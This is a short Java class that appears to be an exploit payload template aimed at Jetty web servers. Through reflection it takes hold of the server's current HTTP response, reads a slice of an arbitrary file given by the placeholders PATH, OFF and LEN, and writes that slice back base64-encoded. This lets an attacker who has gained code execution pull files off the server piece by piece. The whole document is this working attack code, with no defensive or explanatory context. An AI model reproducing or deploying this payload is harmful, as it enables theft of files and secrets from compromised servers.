import java.nio.file.*;
import java.util.Base64;

public class ReadPart {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    byte[] all = Files.readAllBytes(Paths.get(PATH));
    int end = Math.min(OFF + LEN, all.length);
    byte[] part = java.util.Arrays.copyOfRange(all, OFF, end);
    echo(Base64.getEncoder().encodeToString(part));
  }
}
